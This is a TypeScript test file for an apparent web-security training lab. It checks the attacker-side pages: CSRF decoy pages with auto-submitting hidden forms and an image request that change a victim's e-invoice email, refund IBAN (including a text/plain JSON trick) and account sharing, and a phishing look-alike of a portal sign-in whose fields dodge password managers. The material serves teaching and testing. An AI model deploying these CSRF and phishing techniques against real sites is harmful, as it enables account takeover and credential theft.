import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { readFileSync, readdirSync } from "node:fs";
import { ATTACKER_PAGE, ATTACKER_PAGES, PAGE_NAME, pagesMatching, pagesOfKind } from "../../packages/trace/src/attacker-pages.ts";

// The attacker's pages (attacker/pages, served by attacker/collector.py on 8091): the CSRF decoys
// and the phishing look-alike the A01 lessons use, and the A07 fixation pages that only redirect.

const USE_COOKIE_PAGES = ["cleartext-login", "ecb-prefs-cookie", "jwt-alg-none", "jwt-weak-secret", "random-share-link", "token-in-localstorage", "nosqli-login-bypass", "xss-cookie-theft", "session-logout", "mfa-code-brute-force"].map((v) => `phish/use-cookie-${v}`);
const pages = new URL("../../attacker/pages/", import.meta.url);
const read = (name: string) => readFileSync(new URL(name, pages), "utf8");
const lessonPages = readdirSync(pages).filter((f) => /^(csrf|phish)-.*\.html$/.test(f));

test("frame.js is the shop's frame.js, byte for byte", () => {
  assert.equal(read("frame.js"), readFileSync(new URL("../../targets/shop/src/public/frame.js", import.meta.url), "utf8"));
});

test("frame.js is the same file in the shop, the portal, the intranet, Fjordpost Mail and the attacker pages", () => {
  const copies = ["targets/shop/src/public/frame.js", "targets/portal/src/public/frame.js", "targets/intranet/www/static/frame.js", "mail/src/public/frame.js", "attacker/pages/frame.js"].map((p) =>
    readFileSync(new URL(`../../${p}`, import.meta.url), "utf8"),
  );
  assert.equal(copies.length, 5);
  for (const c of copies) assert.equal(c, copies[0]);
  assert.match(copies[0]!, /nordvik:fill/);
});

test("every page the collector serves exists", () => {
  for (const name of [
    "csrf-einvoice.html",
    "csrf-einvoice-quiet.html",
    "csrf-refund.html",
    "csrf-refund-json.html",
    "csrf-sharing.html",
    "csrf-sharing-notoken.html",
    "phish-portal.html",
  ]) {
    assert.ok(lessonPages.includes(name), name);
  }
});

test("CR4: the collector serves exactly ATTACKER_PAGES, by the shared page pattern", () => {
  const py = readFileSync(new URL("../../attacker/collector.py", import.meta.url), "utf8");
  const block = /^PAGES = \{\n([\s\S]*?)\n\}$/m.exec(py)?.[1] ?? "";
  const redirects: string[] = [];
  const views: string[] = [];
  const keys = [...block.matchAll(/^ {4}\("([a-z]+)", "([a-z0-9-]+)"\): \(("[a-z0-9-]+\.html"|"redirect"|REDIRECT|VIEW), ("[a-z0-9-]+"|None)\),$/gm)].map((m) => {
    if (m[3] === "VIEW") {
      // A view the collector draws from its log (D2: loot/oob): no file, and it attacks no lesson.
      assert.equal(m[4], "None", `${m[1]}/${m[2]}: a view names no variant`);
      views.push(`${m[1]}/${m[2]}`);
      return `${m[1]}/${m[2]}`;
    }
    const file = m[3] === "REDIRECT" ? "redirect" : m[3]!.slice(1, -1);
    assert.notEqual(m[4], "None", `${m[1]}/${m[2]} names its variant`);
    // One use-cookie page per lesson, named after it: a stash of another lesson cannot land on this page.
    if (m[2]!.startsWith("use-cookie")) assert.equal(`"${m[2]!.slice("use-cookie-".length)}"`, m[4], `${m[2]} is its lesson's page`);
    if (file === "redirect") redirects.push(`${m[1]}/${m[2]}`);
    else assert.equal(file, `${m[1]}-${m[2]}.html`, "each page's file is <kind>-<page>.html");
    return `${m[1]}/${m[2]}`;
  });
  assert.equal(keys.length, block.split("\n").length, "every PAGES line is read");
  assert.deepEqual(keys, [...ATTACKER_PAGES]);
  assert.deepEqual(redirects, ["phish/portal-sid", "phish/portal-sid-issued", "phish/sso", "phish/sso-issued", ...USE_COOKIE_PAGES], "the fixation pages and the use-cookie pages redirect, with no file");
  const route = /^PAGE_ROUTE = re\.compile\(r"(.*)"\)$/m.exec(py)?.[1];
  assert.deepEqual(views, ["loot/oob"], "the one view is the out-of-band callbacks page");
  assert.equal(route, `^/(csrf|phish|loot)/(${PAGE_NAME})/([a-z]+)$`);
  assert.equal(ATTACKER_PAGE, `(?:csrf|phish|loot)/${PAGE_NAME}`);
  for (const page of ATTACKER_PAGES) assert.match(page, new RegExp(`^${ATTACKER_PAGE}$`), page);
});

test("every csrf and phish page targets {{portal}}, reports to the presenter and has no inline script", () => {
  for (const name of lessonPages) {
    const page = read(name);
    assert.match(page, /\{\{portal\}\}/, `${name} uses {{portal}}`);
    assert.match(page, /<html lang="en" data-presenter-origin="\{\{presenter\}\}">/, `${name} presenter origin`);
    assert.match(page, /<script src="\/pages\/frame\.js" defer><\/script>/, `${name} loads frame.js`);
    for (const tag of page.match(/<script\b[^>]*>/gi) ?? []) assert.match(tag, /\bsrc=/, `${name}: ${tag}`);
    assert.doesNotMatch(page, /\son[a-z]+=/i, `${name} has no inline event handler`);
    assert.doesNotMatch(page, /\bstyle=/i, `${name} has no inline style`);
    // Only the known placeholders (the collector replaces exactly these).
    for (const m of page.matchAll(/\{\{(\w+)\}\}/g)) assert.ok(["portal", "portal_origin", "presenter", "mode"].includes(m[1]!), `${name}: {{${m[1]}}}`);
  }
});

test("inside an <img> or <form> start tag, every attribute is on a line of its own", () => {
  const attr = /^ {2}[\w-]+(=("[^"\n]*"|'[^'\n]*'))?>?$/;
  for (const name of lessonPages.filter((n) => n.startsWith("csrf-"))) {
    const tags = [...read(name).matchAll(/<(img|form)\b[^>]*>/g)].map((m) => m[0]);
    assert.equal(tags.length, 1, `${name}: one attack element`);
    const [first, ...rest] = tags[0]!.split("\n");
    assert.match(first!, /^<(img|form)$/, `${name}: the tag name stands alone`);
    assert.ok(rest.length >= 4, `${name}: attributes on separate lines`);
    for (const line of rest) assert.match(line, attr, `${name}: ${line}`);
  }
});

test("the CSRF decoys carry their exact request", () => {
  // The element spans lines (one attribute per line); compare it with the line breaks folded to spaces.
  const flat = (name: string) => read(name).replace(/\n\s*/g, " ");
  const img = '<img src="{{portal}}/account/einvoice?email=billing@nordvik-outlet.example" width="1" height="1" alt="">';
  assert.ok(flat("csrf-einvoice.html").includes(img));
  assert.ok(flat("csrf-einvoice-quiet.html").includes(img.replace(' alt="">', ' alt="" referrerpolicy="no-referrer">')));
  const refund = flat("csrf-refund.html");
  assert.ok(refund.includes('<iframe name="sink" hidden></iframe> <form data-autosubmit method="post" action="{{portal}}/account/refund" target="sink"> <input type="hidden" name="iban" value="SE00 9999 8888 7777 6666 5555"> </form>'), refund);
  const json = read("csrf-refund-json.html");
  assert.ok(flat("csrf-refund-json.html").includes('<form data-autosubmit method="post" action="{{portal}}/account/refund" target="sink" enctype="text/plain">'));
  assert.ok(json.includes(`<input type="hidden" name='{"iban":"SE00 9999 8888 7777 6666 5555","pad":"' value='"}'>`));
  const sharing = read("csrf-sharing.html");
  assert.match(sharing, /action="\{\{portal\}\}\/account\/sharing"/);
  assert.match(sharing, /name="username" value="anna\.berg"/);
  assert.match(sharing, /name="csrf" value="[0-9a-f]{64}"/);
  const notoken = read("csrf-sharing-notoken.html");
  assert.match(notoken, /action="\{\{portal\}\}\/account\/sharing"/);
  assert.match(notoken, /name="username" value="anna\.berg"/);
  assert.doesNotMatch(notoken, /name="csrf"/);
  for (const name of lessonPages.filter((n) => n.startsWith("csrf-"))) {
    const page = read(name);
    assert.match(page, /Nordvik Outlet: winter sale, up to 60 % off/, `${name} decoy`);
    assert.match(page, /Thanks for visiting!/, `${name} thanks`);
    assert.doesNotMatch(page, /<a\b/i, `${name} has no links`);
  }
});

test("the phishing page looks like the portal's sign-in and posts to itself", () => {
  const page = read("phish-portal.html");
  // Hotlinked from the real portal, as phishing kits do.
  assert.match(page, /<link rel="stylesheet" href="\{\{portal_origin\}\}\/static\/nordvik\.css">/);
  assert.match(page, /Your session timed out for security reasons\. Please sign in again\./);
  assert.match(page, /<form method="post" action="\{\{mode\}\}"[^>]* autocomplete="off">/, "posts to itself");
  const quiet = 'autocomplete="off" autocapitalize="none" spellcheck="false" data-1p-ignore data-bwignore data-lpignore="true" data-form-type="other"';
  assert.ok(page.includes(`<input name="customer" ${quiet} required>`), "customer field is QUIET");
  assert.ok(page.includes(`<input name="secret" type="text" class="masked" ${quiet} required>`), "secret field is QUIET and masked");
  assert.doesNotMatch(page, /type="password"/);
  // The {{portal}} base is where the look-alike's links point (the real portal's mode).
  assert.match(page, /href="\{\{portal\}\}\/"/);
});

test("pagesMatching takes exactly the listed pages that start with a prefix, anchored", () => {
  const sso = pagesMatching("phish/sso");
  assert.match("phish/sso", sso);
  assert.match("phish/sso-issued", sso);
  for (const no of ["phish/sso-x", "phish/portal-sid", "phish/sso/naive", "xphish/sso", "phish/ss"]) assert.doesNotMatch(no, sso, no);
  const sid = pagesMatching("phish/portal-sid");
  assert.match("phish/portal-sid", sid);
  assert.match("phish/portal-sid-issued", sid);
  assert.doesNotMatch("phish/portal", sid);
  assert.equal(pagesOfKind("csrf").source, pagesMatching("csrf/").source, "pagesOfKind is pagesMatching(kind/)");
  assert.doesNotMatch("phish/sso", pagesOfKind("csrf"));
});

test("pagesOfKind(\"loot\") is exactly loot/oob, and no other kind takes it", () => {
  assert.equal(pagesOfKind("loot").source, "^(?:loot\\/oob)$");
  assert.match("loot/oob", pagesOfKind("loot"));
  for (const kind of ["csrf", "phish"] as const) assert.doesNotMatch("loot/oob", pagesOfKind(kind), kind);
  for (const other of ["loot/", "loot/oob/vulnerable", "loot/oobx", "loot/x"]) assert.doesNotMatch(other, pagesOfKind("loot"), other);
});

test("pagesMatching cuts only at a name boundary: the name itself, or a longer name after a `-`", () => {
  // A prefix names whole pages plus their `-` variants: phish/portal takes phish/portal-sid* too.
  const portal = pagesMatching("phish/portal");
  for (const yes of ["phish/portal", "phish/portal-sid", "phish/portal-sid-issued"]) assert.match(yes, portal, yes);
  // A cut in the middle of a name is not a page family: it throws instead of matching.
  for (const mid of ["phish/ss", "phish/portal-s", "csrf/refund-js", "csrf"]) {
    assert.throws(() => pagesMatching(mid), /no attacker page/, mid);
  }
  assert.match("csrf/refund-json", pagesMatching("csrf/refund"));
});

// The collector's rendered pages, as the attacker box serves them (python3 runs collector.py with the
// pages folder swapped in, like the stash test in attacker-tools.test.ts).
const hasPython = spawnSync("python3", ["--version"]).status === 0;
const rendered = (): Record<string, string> => {
  const code = `
import json
src = open(${JSON.stringify(new URL("../../attacker/collector.py", import.meta.url).pathname)}).read().replace('PAGES_DIR = "/opt/pages"', 'PAGES_DIR = ${JSON.stringify(new URL("../../attacker/pages", import.meta.url).pathname)}')
ns = {"__name__": "collector_under_test"}
exec(compile(src, "collector.py", "exec"), ns)
print(json.dumps({"%s/%s/%s" % (k[0][0], k[0][1], k[1]): v.decode() for k, v in ns["RENDERED"].items() if k[0][0] == "csrf" or k[0][1] == "portal"}))
`;
  const r = spawnSync("python3", ["-I", "-c", code], { encoding: "utf8", env: { COLLECTOR_BIND: "127.0.0.1" } });
  assert.equal(r.status, 0, r.stderr);
  return JSON.parse(r.stdout);
};

test("a rendered page has no placeholder and no scan marker", { skip: !hasPython && "python3 missing" }, () => {
  const all = rendered();
  assert.ok(Object.keys(all).length >= 21, "every csrf page in every mode");
  for (const [key, page] of Object.entries(all)) {
    assert.doesNotMatch(page, /\{\{/, key);
    assert.doesNotMatch(page, /secret-scan/, key);
  }
});

test("each page's attack element is on lines of its own", { skip: !hasPython && "python3 missing" }, () => {
  for (const [key, page] of Object.entries(rendered())) {
    if (!key.startsWith("csrf/")) continue;
    const lines = page.split("\n").filter((l) => /<img|<form/.test(l));
    assert.equal(lines.length, 1, `${key}: one line holds the attack element`);
    assert.match(lines[0]!, /^<(img|form)$/, `${key}: ${lines[0]}`);
  }
});
